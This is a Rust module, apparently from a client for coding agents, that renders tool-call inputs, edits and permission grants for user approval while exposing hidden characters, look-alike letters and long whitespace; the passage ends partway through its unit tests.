//! A tool call's input as a person reads it: text with its real line breaks,
//! and invisible characters written out.
//!
//! The user approves what this shows, so every field of the input is in it,
//! also the ones globe doesn't know. A field gets a place of its own only when
//! that place shows all of it, and every other one is listed by name, in the
//! order the input has them.

use std::borrow::Cow;
use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write;
use std::ops::Range;
use std::path::{Component, Path};

use serde_json::Value;

use crate::{
    claude,
    runtime::codex,
    session::{Ask, Grant, ItemContent, ToolInput, Turn},
};

mod words;
pub use words::changed_words;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Tone {
    /// The file a call works on. `name` says what happens to it, if it says.
    File,
    /// A field, under `name`.
    Field,
    /// A line that an edit leaves as it was.
    Same,
    Removed,
    Added,
    /// What the agent asked the user, and what the user chose.
    Question,
    Answer,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Block {
    pub tone: Tone,
    pub name: Option<String>,
    pub text: String,
}

/// The blocks that show `input`. A file inside one of `folders` is named from
/// there.
pub fn blocks(input: &Value, folders: &[&Path]) -> Vec<Block> {
    let mut out = Vec::new();
    let plan = claude::plan(input);
    let Value::Object(input) = input else {
        flatten(&mut out, "input".into(), input);
        return out;
    };
    if let Some(plan) = plan {
        push(&mut out, Tone::Field, None, plan);
        let rest = input.iter();
        for (name, value) in rest.filter(|(name, _)| !claude::PLAN_FIELDS.contains(&name.as_str()))
        {
            flatten(&mut out, name.clone(), value);
        }
        return out;
    }
    // The fields that have a place of their own. The rest are listed by name.
    let mut taken = Vec::new();
    let text = |name: &str| input.get(name).and_then(Value::as_str);

    let named = claude::FILES
        .into_iter()
        .filter(|name| text(name).is_some());
    let files = named.count();
    for name in claude::FILES {
        if let Some(path) = text(name) {
            let label = (files > 1).then_some(name);
            push(&mut out, Tone::File, label, within(path, folders));
            taken.push(name);
        }
    }

    let command = text("command");
    if command.is_some() {
        taken.push("command");
    }
    let [old, new] = claude::EDIT;
    let edit = match (text(old), text(new)) {
        (Some(a), Some(b)) if !(a.is_empty() && b.is_empty()) => {
            taken.extend(claude::EDIT);
            Some((a, b))
        }
        _ => None,
    };
    let changes = input.get("changes").and_then(codex::items::changes);
    if changes.is_some() {
        taken.push("changes");
    }
    // The whole new text of a file.
    let content = text("content").filter(|_| files == 1 && edit.is_none());
    if content.is_some() {
        taken.push("content");
    }
    // An agent's own words about its command, which can be wrong.
    let described = text("description").filter(|_| command.is_some());
    if let Some(described) = described {
        push(&mut out, Tone::Field, Some("described as"), described);
        taken.push("description");
    }
    // The change below shows all that an edit with this off does.
    match input.get("replace_all").and_then(Value::as_bool) {
        Some(all) if edit.is_some() => {
            taken.push("replace_all");
            if all {
                let every = "every place in the file with this text";
                push(&mut out, Tone::Field, Some("changes"), every);
            }
        }
        _ => {}
    }
    let fields = || {
        input
            .iter()
            .filter(|(name, _)| !taken.contains(&name.as_str()))
    };

    // Short fields come first, so that a flag such as one that turns the
    // sandbox off can't sit below a long command.
    let long = |value: &Value| match value {
        Value::Object(map) => !map.is_empty(),
        Value::Array(list) => !list.is_empty(),
        Value::String(text) => text.trim_end_matches('\n').contains('\n'),
        _ => false,
    };
    for (name, value) in fields().filter(|(_, value)| !long(value)) {
        flatten(&mut out, name.clone(), value);
    }
    if let Some(command) = command {
        push(&mut out, Tone::Field, Some("command"), command);
    }
    if let Some((old, new)) = edit {
        difference(&mut out, old, new);
    }
    if let Some(content) = content {
        let content = content.strip_suffix('\n').unwrap_or(content);
        marked(&mut out, Tone::Added, "+ ", &lines(content));
        if content.is_empty() {
            push(&mut out, Tone::Field, Some("content"), "\"\"");
        }
    }
    for change in changes.into_iter().flatten() {
        changed(&mut out, change, folders);
    }
    for (name, value) in fields().filter(|(_, value)| long(value)) {
        flatten(&mut out, name.clone(), value);
    }
    out
}

/// What a call would do, as the words before and the name of what it is done to,
/// such as "Edit" and `src/hours.ts`. Only a call that Globe knows has a name
/// there. Everything else about the call is in its [`blocks`].
pub fn asks(tool: &str, input: &Value, folders: &[&Path]) -> (String, Option<String>) {
    // A name stays on one line, so it can't pass for the end of the sentence.
    let name = |text: &str| visible(text).replace('\n', "\\n");
    let mut files = claude::files(input);
    let file = files.next().filter(|_| files.next().is_none());
    let file = file.map(|path| name(within(path, folders)));
    let changes = input.get("changes").and_then(codex::items::changes);
    if let Some(changes) = changes {
        use codex::items::How;
        return match &changes[..] {
            [change] => {
                let verb = match change.how {
                    How::Added => "Create",
                    How::Deleted => "Delete",
                    How::Updated | How::Unsaid => "Edit",
                };
                (verb.into(), Some(name(within(&change.path, folders))))
            }
            many => (format!("Change {} files", many.len()), None),
        };
    }
    let verb = match (Work::of(tool), file.is_some()) {
        (Work::Plan, _) => {
            let start = match claude::plan(input) {
                Some(plan) if !plan.trim().is_empty() => "Start with this plan",
                _ => "Start without a written plan",
            };
            return (start.into(), None);
        }
        (Work::Command, _) => return ("Run this command".into(), None),
        (Work::Web, _) => return ("Use the web for this".into(), None),
        (Work::Search, _) => return ("Search for this".into(), None),
        (Work::Agent, _) => return ("Start a subagent for this".into(), None),
        (Work::Read, true) => "Read",
        (Work::Edit, true) => match (tool, input["edit_mode"].as_str()) {
            ("Write", _) => "Write",
            ("NotebookEdit", Some("insert")) => "Add a cell to",
            ("NotebookEdit", Some("delete")) => "Delete a cell from",
            ("NotebookEdit", _) => "Change a cell in",
            _ => "Edit",
        },
        _ => return ("Use".into(), Some(name(tool))),
    };
    (verb.into(), file)
}

/// The agent's questions, each with what the user chose. `None` if the input
/// holds no questions.
pub fn exchange(input: &Value, answers: &[String]) -> Option<Vec<Block>> {
    let questions = claude::questions(input)?;
    let mut out = Vec::new();
    for (i, question) in questions.iter().enumerate() {
        push(&mut out, Tone::Question, None, &question.text);
        if let Some(answer) = answers.get(i) {
            push(&mut out, Tone::Answer, None, answer);
            continue;
        }
        for option in &question.options {
            push(&mut out, Tone::Same, None, &format!("  {}", option.label));
        }
    }
    Some(out)
}

/// One short line that says what a call did.
pub fn summary(input: &Value, folders: &[&Path]) -> String {
    if let Some(command) = input["command"].as_str() {
        return line(command);
    }
    if let Some(plan) = claude::plan(input) {
        // Its title is a heading.
        let mut lines = plan.lines().map(|line| line.trim_start_matches(['#', ' ']));
        return line(lines.find(|line| !line.is_empty()).unwrap_or_default());
    }
    if let Some(questions) = claude::questions(input) {
        let texts: Vec<_> = questions.iter().map(|q| q.text.as_str()).collect();
        return line(&texts.join(" "));
    }
    let files: Vec<_> = claude::files(input)
        .chain(codex::items::files(input))
        .map(|path| within(path, folders))
        .collect();
    if !files.is_empty() {
        return line(&files.join(", "));
    }
    let known = claude::SUMMARY
        .iter()
        .find_map(|name| input[*name].as_str());
    let any = || input.as_object()?.values().find_map(Value::as_str);
    known.or_else(any).map(line).unwrap_or_default()
}

/// What kind of work a call does, in the order a [`tally`] names it.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Work {
    Edit,
    Command,
    Read,
    Search,
    Web,
    Agent,
    /// Asking the user something.
    Question,
    /// A plan for the user to agree to.
    Plan,
    Other,
}

/// How a call went, as far as the words for it depend on that.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Went {
    /// It waits for the user to allow it.
    Asking,
    Underway,
    Done,
    /// It ended in an error, or nobody knows how it ended.
    Failed,
    /// It was kept from running.
    Refused,
}

impl Work {
    pub fn of(tool: &str) -> Self {
        match tool {
            "Edit" | "MultiEdit" | "Write" | "NotebookEdit" | "Edit files" => Self::Edit,
            "Bash" | "Shell" => Self::Command,
            "Read" => Self::Read,
            "Grep" | "Glob" => Self::Search,
            "WebFetch" | "WebSearch" | "Web search" => Self::Web,
            "Task" | "Agent" => Self::Agent,
            claude::QUESTION => Self::Question,
            claude::PLAN => Self::Plan,
            _ => Self::Other,
        }
    }

    /// The verb before what one call works on, or `None` where the tool's own
    /// name says more. A command that failed did run.
    pub fn verb(self, went: Went) -> Option<&'static str> {
        let [asking, doing, done, failed, refused] = match self {
            Self::Edit => [
                "Wants to edit",
                "Editing",
                "Edited",
                "Tried to edit",
                "Didn’t edit",
            ],
            Self::Command => ["Wants to run", "Running", "Ran", "Ran", "Didn’t run"],
            Self::Read => [
                "Wants to read",
                "Reading",
                "Read",
                "Tried to read",
                "Didn’t read",
            ],
            Self::Question => [
                "Asks you",
                "Asks you",
                "You answered",
                "Asked you",
                "Asked you",
            ],
            Self::Search => [
                "Wants to search for",
                "Searching for",
                "Searched for",
                "Tried to search for",
                "Didn’t search for",
            ],
            Self::Plan => [
                "Has a plan:",
                "Has a plan:",
                "You agreed to the plan",
                "Had a plan:",
                "Didn’t start on the plan",
            ],
            Self::Web | Self::Agent | Self::Other => return None,
        };
        Some(match went {
            Went::Asking => asking,
            Went::Underway => doing,
            Went::Done => done,
            Went::Failed => failed,
            Went::Refused => refused,
        })
    }

    /// Whether a [`tally`] of what was done counts such a call. After a reply, a
    /// call that is under way runs in the background, and it was started.
    pub fn counts(self, went: Went) -> bool {
        match went {
            Went::Underway | Went::Done => true,
            Went::Failed => !matches!(
                self,
                Self::Edit | Self::Read | Self::Search | Self::Question | Self::Plan
            ),
            Went::Asking | Went::Refused => false,
        }
    }

    fn count(self, n: usize, alone: bool) -> String {
        let s = if n == 1 { "" } else { "s" };
        match self {
            Self::Edit => format!("edited {n} file{s}"),
            Self::Command => format!("ran {n} command{s}"),
            Self::Read => format!("read {n} file{s}"),
            Self::Search => format!("searched {n} time{s}"),
            Self::Web => format!("used the web {n} time{s}"),
            Self::Agent => format!("asked {n} agent{s}"),
            Self::Question => format!("asked you {n} time{s}"),
            Self::Plan => format!("made {n} plan{s}"),
            Self::Other if alone => format!("used {n} tool{s}"),
            Self::Other => format!("used {n} other tool{s}"),
        }
    }
}

/// One line that says what several calls did, from the work and the files of
/// each. A file that was read or edited twice counts once.
pub fn tally<'a>(calls: impl IntoIterator<Item = (Work, &'a [String])>) -> String {
    let mut counts = BTreeMap::<Work, (BTreeSet<&str>, usize)>::new();
    for (work, files) in calls {
        let (names, others) = counts.entry(work).or_default();
        match files {
            files if !files.is_empty() && matches!(work, Work::Edit | Work::Read) => {
                names.extend(files.iter().map(String::as_str));
            }
            _ => *others += 1,
        }
    }
    let alone = counts.len() == 1;
    let parts: Vec<_> = counts
        .into_iter()
        .map(|(work, (names, others))| work.count(names.len() + others, alone))
        .collect();
    let mut line = parts.join(", ");
    if let Some(first) = line.get_mut(..1) {
        first.make_ascii_uppercase();
    }
    line
}

/// What the agent asks, as one short question. It only tells threads apart in a
/// list. The user answers what [`blocks`] shows.
pub fn headline(ask: &Ask, folders: &[&Path]) -> String {
    let (tool, input, description) = match ask {
        Ask::Question { questions, .. } => {
            let first = questions.first().map(|question| line(&question.text));
            return first.unwrap_or_else(|| "Has a question".into());
        }
        Ask::Permission {
            tool,
            input,
            description,
            ..
        } => (tool, input, description),
    };
    let subject = summary(input, folders);
    let verb = match Work::of(tool) {
        Work::Edit => "Edit",
        Work::Command => "Run",
        Work::Read => "Read",
        Work::Search => "Search for",
        Work::Question => return "Has a question".into(),
        Work::Plan => return "Has a plan for you".into(),
        Work::Web | Work::Agent | Work::Other => return format!("Use {}?", line(tool)),
    };
    // An agent describes a command in fewer words than the command has.
    let said = description.as_deref().map(line).unwrap_or_default();
    let what = match Work::of(tool) {
        Work::Command if !said.is_empty() => said,
        _ => format!("{verb} {subject}"),
    };
    format!("{}?", what.trim_end_matches(['?', '.', ' ']))
}

/// What a running turn is doing now. It changes with the step, not with each
/// word that arrives.
pub fn step(turn: &Turn, folders: &[&Path]) -> String {
    // Calls that run at the same time are the last ones, so a long turn costs
    // no more than a short one.
    let underway = turn.items.iter().rev().take(16).find_map(|item| {
        let ItemContent::ToolCall(call) = &item.content else {
            return None;
        };
        (call.result.is_none() && !call.refused()).then_some(call)
    });
    let Some(call) = underway else {
        let writes = turn.items.last().map(|item| &item.content);
        return match writes {
            Some(ItemContent::Text(_)) => "Writing".into(),
            _ => "Thinking".into(),
        };
    };
    let subject = match &call.input {
        ToolInput::Complete(input) => summary(input, folders),
        ToolInput::Partial(_) => String::new(),
    };
    match Work::of(&call.name).verb(Went::Underway) {
        Some(verb) => format!("{verb} {subject}").trim_end().to_owned(),
        None if subject.is_empty() => format!("Using {}", line(&call.name)),
        None => subject,
    }
}

/// The first line of `text` that says something, with its spaces collapsed so
/// that they can't push anything to another part of the row.
pub fn line(text: &str) -> String {
    const LONGEST: usize = 200;
    let mut lines = text.lines().filter(|line| !line.trim().is_empty());
    let Some(first) = lines.next() else {
        return String::new();
    };
    let end = first.floor_char_boundary(LONGEST);
    let more = end < first.len() || lines.next().is_some();
    let shown = visible(&first[..end]);
    let mut shown: Vec<&str> = shown.split([' ', '\t']).filter(|w| !w.is_empty()).collect();
    if more {
        shown.push("…");
    }
    in_order(&shown.join(" "))
}

/// What `grants` cover, in words, the widest first: what may be done, then the
/// command, path or host it may be done to. `held` are the ones that the agent
/// has already, which can make a new one wider.
pub fn grants(grants: &[Grant], held: &[Grant]) -> Vec<(String, Option<String>)> {
    let edits = grants.contains(&Grant::Edits) || held.contains(&Grant::Edits);
    let mut sorted: Vec<&Grant> = grants.iter().collect();
    sorted.sort_by_key(|grant| match grant {
        Grant::Edits | Grant::Tool { rule: None, .. } => (0, 0),
        // The root folder covers more than one deep inside it.
        Grant::Folder(folder) => (1, Path::new(folder).components().count()),
        Grant::Tool { .. } | Grant::Host { .. } => (2, 0),
        Grant::Files(_) | Grant::Command { .. } => (3, 0),
    });
    sorted
        .into_iter()
        .map(|grant| words(grant, edits))
        .collect()
}

/// One of [`grants`]. It must not read as narrower than it is. `edits` is
/// whether the agent may change files in the folders of the thread, which a
/// folder it is given becomes one of.
fn words(grant: &Grant, edits: bool) -> (String, Option<String>) {
    let whole = |text: &str| Some(visible(text).into_owned());
    // A name or a path stays on one line, so it can't pass for two.
    let name = |text: &str| visible(text).replace('\n', "\\n");
    match grant {
        Grant::Tool { tool, rule } => {
            let rule = rule.as_deref();
            // Claude Code reads `*` as any text, and `//` as the root folder.
            let path = rule.map(|r| {
                r.strip_prefix('/')
                    .filter(|p| p.starts_with('/'))
                    .unwrap_or(r)
            });
            match (tool.as_str(), rule) {
                ("Bash", None) => ("Run any command".into(), None),
                ("Bash", Some(r)) if r.contains('*') || r.ends_with(":*") => {
                    ("Run commands matching".into(), whole(r))
                }
                ("Bash", Some(r)) => ("Run".into(), whole(r)),
                ("Read", None) => ("Read any file".into(), None),
                ("Read", Some(_)) => ("Read files matching".into(), path.and_then(whole)),
                ("Edit" | "Write", None) => ("Change any file".into(), None),
                ("Edit" | "Write", Some(_)) => {
                    ("Change files matching".into(), path.and_then(whole))
                }
                (tool, None) => (format!("Use {} with any input", name(tool)), None),
                (tool, Some(r)) => (format!("Use {} for", name(tool)), whole(r)),
            }
        }
        Grant::Folder(folder) if edits => (
            "Read, change, move and delete files in".into(),
            Some(name(folder)),
        ),
        Grant::Folder(folder) => ("Read files in".into(), Some(name(folder))),
        // The commands are the ones Claude Code's permission modes page lists.
        Grant::Edits => (
            "Change, move and delete any file in this thread’s folder, also with the commands \
             mkdir, touch, rm, rmdir, mv, cp and sed"
                .into(),
            None,
        ),
        Grant::Files(files) => {
            let files: Vec<String> = files.iter().map(|file| name(file)).collect();
            ("Change or delete".into(), Some(files.join("\n")))
        }
        Grant::Command { command, folder } => (
            format!("Run this again in {}", name(folder)),
            whole(command),
        ),
        Grant::Host { host, protocol } => (
            "Connect to".into(),
            Some(format!("{} ({})", name(host), name(protocol))),
        ),
    }
}

/// Writes out the characters that don't show, or that change which way the
/// text around them runs. Newlines and tabs stay.
pub fn visible(text: &str) -> Cow<'_, str> {
    match written_out(text) {
        (_, places) if places.is_empty() => text.into(),
        (shown, _) => shown.into(),
    }
}

/// [`visible`] text with the places of what was written out, which tell it from
/// the same words in the text itself.
pub fn written_out(text: &str) -> (String, Vec<Range<usize>>) {
    let mut shown = String::with_capacity(text.len());
    let mut places = Vec::new();
    let mut before = None;
    for (i, c) in text.char_indices() {
        let start = shown.len();
        if !hidden(c) || joins(before, c, text[i + c.len_utf8()..].chars().next()) {
            shown.push(c);
        } else if c == '\r' {
            shown.push_str("\\r");
        } else {
            let _ = write!(shown, "\\u{{{:x}}}", u32::from(c));
        }
        if shown.len() - start != c.len_utf8() {
            places.push(start..shown.len());
        }
        before = Some(c);
    }
    (shown, places)
}

/// Whether a joiner is part of how this is spelled. Emoji are joined into one,
/// and Persian and the scripts of India need both joiners inside words. Between
/// other letters they can only deceive.
fn joins(before: Option<char>, c: char, after: Option<char>) -> bool {
    let emoji = |c| {
        matches!(c, '\u{2190}'..='\u{21ff}' | '\u{2300}'..='\u{27bf}' | '\u{2b00}'..='\u{2bff}'
            | '\u{1f000}'..='\u{1faff}')
    };
    // The one selector in common use asks for the coloured form of a sign, or belongs
    // to a key such as 1️⃣. Nothing can be told with it there.
    if c == '\u{fe0f}' {
        let sign = |c| {
            emoji(c)
                || matches!(
                    c,
                    '©' | '®' | '‼' | '⁉' | '™' | 'ℹ' | '〰' | '〽' | '㊗' | '㊙'
                )
        };
        let key = |c: char| c.is_ascii_digit() || matches!(c, '#' | '*');
        return before.is_some_and(|c| sign(c) || key(c) && after == Some('\u{20e3}'));
    }
    let (Some(before), Some(after)) = (before, after) else {
        return false;
    };
    // Scripts whose letters take another shape beside each other.
    let script = |c| match c {
        '\u{600}'..='\u{6ff}' | '\u{750}'..='\u{77f}' | '\u{8a0}'..='\u{8ff}' => Some(0),
        // Each of them has 128 places: Devanagari, Bengali and so on to Sinhala.
        '\u{900}'..='\u{dff}' => Some(u32::from(c) / 128),
        _ => None,
    };
    let spelled = matches!(c, '\u{200c}' | '\u{200d}') && script(before).is_some();
    // Many emoji have a mark after them that asks for the coloured picture.
    let joined = c == '\u{200d}' && (emoji(before) || before == '\u{fe0f}') && emoji(after);
    joined || spelled && script(before) == script(after)
}

/// `text`, as in a [`Block`] of this tone, so that nothing in it can pass for
/// something else. It is for what the user is about to allow. Prose in any
/// language has to stay as it is, so nothing else is shown this way.
///
/// - Many blank lines, or a long gap in a line, become one mark with their
///   number. They would push the rest out of view.
/// - A space that is not a plain one is written out, and so is a letter that
///   looks like a Latin one inside a Latin word, as in `аpple.com`.
/// - Each word that is written from right to left keeps its place. Without that,
///   the two files of `cp a b` trade places when both have Hebrew names.
pub fn unmistakable(text: &str, tone: Tone) -> String {
    /// Lines and columns that a person would still look past.
    const BLANK: usize = 3;
    const GAP: usize = 40;
    // An edit's lines have a mark of two characters.
    let mark = match tone {
        Tone::Same | Tone::Removed | Tone::Added => 2,
        _ => 0,
    };
    let blank = |line: &&str| line.chars().skip(mark).all(char::is_whitespace);
    let all: Vec<&str> = text.split('\n').collect();
    let mut shown = Vec::new();
    for run in all.chunk_by(|a, b| blank(a) == blank(b)) {
        if blank(&run[0]) && run.len() >= BLANK {
            let lead: String = run[0].chars().take(mark).collect();
            shown.push(format!("{lead}⋯ {} blank lines ⋯", run.len()));
        } else {
            shown.extend(run.iter().map(|line| in_order(&plain_letters(line, GAP))));
        }
    }
    shown.join("\n")
}

/// Writes out odd spaces, long gaps and letters that pass for others.
fn plain_letters(line: &str, gap: usize) -> String {
    let odd_space = |c: char| c != ' ' && c != '\t' && c.is_whitespace() || c == '\u{2800}';
    let mut shown = String::with_capacity(line.len());
    let kind = |c: char| match c {
        ' ' | '\t' => 0,
        c if c.is_alphabetic() => 1,
        _ => 2,
    };
    let chars: Vec<char> = line.chars().collect();
    for run in chars.chunk_by(|a, b| kind(*a) == kind(*b)) {
        let latin = run.iter().any(char::is_ascii_alphabetic);
        match kind(run[0]) {
            0 if run.len() >= gap => {
                let _ = write!(shown, " ⋯ {} spaces ⋯ ", run.len());
            }
            _ => {
                for &c in run {
                    if odd_space(c) || (latin && LOOK_LATIN.contains(c)) {
                        let _ = write!(shown, "\\u{{{:x}}}", u32::from(c));
                    } else {
                        shown.push(c);
                    }
                }
            }
        }
    }
    shown
}

/// Cyrillic and Greek letters that most fonts draw like a Latin one.
const LOOK_LATIN: &str = "авеорсухѕіјһԁԛԝАВЕКМНОРСТУХЅІЈԌԚԜοναρυΑΒΕΖΗΙΚΜΝΟΡΤΥΧ";

/// Puts each word that runs from right to left in an isolate, a pair of marks
/// that take no room. The text around it then keeps the order it is written in.
fn in_order(line: &str) -> String {
    let leftward = |c: char| {
        matches!(c,
            '\u{590}'..='\u{8ff}' | '\u{fb1d}'..='\u{fdff}' | '\u{fe70}'..='\u{fefc}'
            | '\u{10800}'..='\u{10fff}' | '\u{1e800}'..='\u{1efff}')
    };
    if !line.chars().any(leftward) {
        return line.to_owned();
    }
    let chars: Vec<char> = line.chars().collect();
    let runs = chars.chunk_by(|a, b| leftward(*a) == leftward(*b));
    runs.flat_map(|run| {
        let isolate = leftward(run[0]);
        let start = isolate.then_some('\u{2067}');
        let end = isolate.then_some('\u{2069}');
        start.into_iter().chain(run.iter().copied()).chain(end)
    })
    .collect()
}

pub fn hidden(c: char) -> bool {
    match c {
        '\n' | '\t' => false,
        // Soft hyphen, fillers and joiners that take no room.
        '\u{ad}' | '\u{34f}' | '\u{115f}' | '\u{1160}' | '\u{17b4}' | '\u{17b5}' | '\u{3164}'
        | '\u{ffa0}' => true,
        // Marks of direction, zero widths and line separators.
        '\u{61c}' | '\u{180e}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}' => true,
        '\u{2060}'..='\u{206f}' | '\u{feff}' | '\u{fff9}'..='\u{fffb}' => true,
        // Tags and selectors can carry a whole hidden sentence.
        '\u{fe00}'..='\u{fe0f}' | '\u{e0000}'..='\u{e0fff}' => true,
        '\u{1bca0}'..='\u{1bca3}' | '\u{1d173}'..='\u{1d17a}' => true,
        c => c.is_control(),
    }
}

/// `path` from the folder that holds it. Anywhere else it stays whole.
fn within<'a>(path: &'a str, folders: &[&Path]) -> &'a str {
    let inside = |folder: &&Path| {
        let rest = Path::new(path).strip_prefix(folder).ok()?;
        let plain = rest
            .components()
            .all(|part| matches!(part, Component::Normal(_)));
        rest.to_str().filter(|rest| plain && !rest.is_empty())
    };
    folders.iter().find_map(inside).unwrap_or(path)
}

fn push(out: &mut Vec<Block>, tone: Tone, name: Option<&str>, text: &str) {
    out.push(Block {
        tone,
        // A name stays on one line, so it can't pass for another field.
        name: name.map(|name| visible(name).replace('\n', "\\n")),
        text: visible(text.strip_suffix('\n').unwrap_or(text)).into_owned(),
    });
}

/// One block for each value in `value`, named by the way to it.
fn flatten(out: &mut Vec<Block>, name: String, value: &Value) {
    match value {
        Value::Object(map) if !map.is_empty() => {
            for (key, value) in map {
                flatten(out, format!("{name}.{key}"), value);
            }
        }
        Value::Array(list) if !list.is_empty() => {
            for (i, value) in list.iter().enumerate() {
                flatten(out, format!("{name}[{i}]"), value);
            }
        }
        Value::String(text) if text.is_empty() => push(out, Tone::Field, Some(&name), "\"\""),
        Value::String(text) => push(out, Tone::Field, Some(&name), text),
        other => push(out, Tone::Field, Some(&name), &other.to_string()),
    }
}

/// Lines of one tone, each behind the mark that says which it is.
fn marked(out: &mut Vec<Block>, tone: Tone, mark: &str, lines: &[&str]) {
    if lines.is_empty() {
        return;
    }
    let text: Vec<_> = lines.iter().map(|line| format!("{mark}{line}")).collect();
    out.push(Block {
        tone,
        name: None,
        text: visible(&text.join("\n")).into_owned(),
    });
}

fn lines(text: &str) -> Vec<&str> {
    if text.is_empty() {
        Vec::new()
    } else {
        text.split('\n').collect()
    }
}

/// What an edit takes out and puts in, between the lines it leaves alone at
/// its two ends.
fn difference(out: &mut Vec<Block>, old: &str, new: &str) {
    // A newline that ends both is not a line. One that ends only one is a change.
    let (old, new) = match (old.strip_suffix('\n'), new.strip_suffix('\n')) {
        (Some(a), Some(b)) if !a.is_empty() && !b.is_empty() => (a, b),
        _ => (old, new),
    };
    let (old, new) = (lines(old), lines(new));
    let start = old.iter().zip(&new).take_while(|(a, b)| a == b).count();
    let end = old[start..]
        .iter()
        .rev()
        .zip(new[start..].iter().rev())
        .take_while(|(a, b)| a == b)
        .count();
    marked(out, Tone::Same, "  ", &old[..start]);
    marked(out, Tone::Removed, "- ", &old[start..old.len() - end]);
    marked(out, Tone::Added, "+ ", &new[start..new.len() - end]);
    marked(out, Tone::Same, "  ", &old[old.len() - end..]);
}

/// One file of a Codex change.
fn changed(out: &mut Vec<Block>, change: codex::items::Change, folders: &[&Path]) {
    use codex::items::How;
    let (label, tone) = match change.how {
        How::Added => (Some("new file"), Some((Tone::Added, "+ "))),
        How::Deleted => (Some("deleted"), Some((Tone::Removed, "- "))),
        How::Updated | How::Unsaid => (None, None),
    };
    push(out, Tone::File, label, within(&change.path, folders));
    if let Some(to) = &change.moved_to {
        push(out, Tone::Field, Some("moves to"), within(to, folders));
    }
    for (name, value) in &change.rest {
        flatten(out, name.clone(), value);
    }
    let diff = change.diff.strip_suffix('\n').unwrap_or(&change.diff);
    let diff = lines(diff);
    if let Some((tone, mark)) = tone {
        marked(out, tone, mark, &diff);
        return;
    }
    // An update comes as a unified diff, which has its own marks.
    let of = |line: &&str| match line.as_bytes().first() {
        Some(b'+') => Tone::Added,
        Some(b'-') => Tone::Removed,
        _ => Tone::Same,
    };
    for run in diff.chunk_by(|a, b| of(a) == of(b)) {
        marked(out, of(&run[0]), "", run);
    }
}

#[cfg(test)]
mod tests {
    use super::{
        Block, Tone, Work, asks, blocks, exchange, headline, step, summary, tally, unmistakable,
        visible, written_out,
    };
    use crate::session::{Ask, BlockContent, Command, Event, Session};
    use serde_json::{Value, json};
    use std::path::Path;

    const FOLDER: &str = "/work/tree";

    #[test]
    fn a_request_is_one_short_question() {
        let ask = |tool: &str, input: Value, description: Option<&str>| {
            let ask = Ask::Permission {
                tool: tool.into(),
                input,
                description: description.map(Into::into),
                grants: Vec::new(),
                why: Default::default(),
            };
            headline(&ask, &[Path::new(FOLDER)])
        };
        let command = json!({"command": "cargo test --locked"});
        assert_eq!(
            ask("Bash", command.clone(), Some("Run tests")),
            "Run tests?"
        );
        assert_eq!(ask("Bash", command, None), "Run cargo test --locked?");
        let file = json!({"file_path": "/work/tree/src/hours.ts"});
        // The CLI describes an edit by the file's name, which says less.
        assert_eq!(ask("Write", file, Some("hours.ts")), "Edit src/hours.ts?");
        assert_eq!(
            ask("mcp__mail__send", json!({}), None),
            "Use mcp__mail__send?"
        );
        let question = json!({"Question": {
            "questions": [{"text": "Which closing time?", "header": null, "options": [], "multi_select": false}],
            "input": {},
        }});
        let question: Ask = serde_json::from_value(question).unwrap();
        assert_eq!(headline(&question, &[]), "Which closing time?");
    }

    #[test]
    fn a_step_changes_with_the_work_and_not_with_each_word() {
        let mut session = Session::new();
        session.apply(Event::Sent(Command::Prompt("Go".into())));
        let now = |session: &Session| step(&session.turns()[0], &[Path::new(FOLDER)]);
        assert_eq!(now(&session), "Thinking");
        let mut say = |number: u64, content: BlockContent| {
            session.apply(Event::BlockCompleted {
                block: serde_json::from_value(number.into()).unwrap(),
                content,
                aborted: false,
            });
            now(&session)
        };
        assert_eq!(say(1, BlockContent::Text("I will look".into())), "Writing");
        let read = json!({"ToolCall": {
            "call": "c1", "name": "Read", "input": {"file_path": "/work/tree/a.rs"},
        }});
        assert_eq!(
            say(2, serde_json::from_value(read).unwrap()),
            "Reading a.rs"
        );
    }

    /// Each block as one string, such as `timeout: 5` or `removed| - old`.
    fn shown(input: Value) -> Vec<String> {
        let text = |block: Block| {
            let tone = match block.tone {
                Tone::File => "file| ",
                Tone::Field => "",
                Tone::Same => "same| ",
                Tone::Removed => "removed| ",
                Tone::Added => "added| ",
                Tone::Question => "question| ",
                Tone::Answer => "answer| ",
            };
            let name = block.name.map_or(String::new(), |name| name + ": ");
            format!("{tone}{name}{}", block.text)
        };
        let folders = [Path::new(FOLDER)];
        blocks(&input, &folders).into_iter().map(text).collect()
    }

    fn line(input: Value) -> String {
        summary(&input, &[Path::new(FOLDER)])
    }

    #[test]
    fn a_command_keeps_its_line_breaks_and_every_other_field_is_listed_first() {
        let input = json!({
            "command": "set -e\nfor f in *; do\n\techo \"$f\"\ndone",
            "dangerouslyDisableSandbox": true,
            "description": "List files",
            "timeout": 5000,
        });
        assert_eq!(
            shown(input.clone()),
            [
                "described as: List files",
                "dangerouslyDisableSandbox: true",
                "timeout: 5000",
                "command: set -e\nfor f in *; do\n\techo \"$f\"\ndone",
            ]
        );
        assert_eq!(line(input), "set -e …");
    }

    #[test]
    fn an_edit_shows_its_file_from_the_folder_and_only_the_lines_that_change() {
        let input = json!({
            "file_path": "/work/tree/src/retry.py",
            "new_string": "def wait():\n    return 2\n    # twice\n# end\n",
            "old_string": "def wait():\n    return 1\n# end\n",
            "replace_all": false,
        });
        assert_eq!(
            shown(input.clone()),
            [
                "file| src/retry.py",
                "same|   def wait():",
                "removed| -     return 1",
                "added| +     return 2\n+     # twice",
                "same|   # end",
            ]
        );
        assert_eq!(line(input), "src/retry.py");
    }

    #[test]
    fn a_new_file_shows_its_path_and_content() {
        let input = json!({ "file_path": "/work/tree/a.txt", "content": "one\ntwo\n" });
        assert_eq!(shown(input), ["file| a.txt", "added| + one\n+ two"]);
        let input = json!({ "file_path": "/work/tree/a.txt", "content": "" });
        assert_eq!(shown(input), ["file| a.txt", "content: \"\""]);
    }

    #[test]
    fn an_edit_of_every_match_says_so_and_no_other_value_is_left_out() {
        let edit = |all: Value| {
            shown(json!({
                "file_path": "a.txt", "old_string": "a", "new_string": "b", "replace_all": all,
            }))
        };
        let every = "changes: every place in the file with this text";
        assert_eq!(edit(json!(true))[1], every);
        assert_eq!(edit(json!(false)).len(), 3);
        for odd in [json!("false"), json!(0), json!(null)] {
            assert_eq!(edit(odd.clone()).len(), 4, "{odd}");
        }
        // Without an edit to show, the field stands alone.
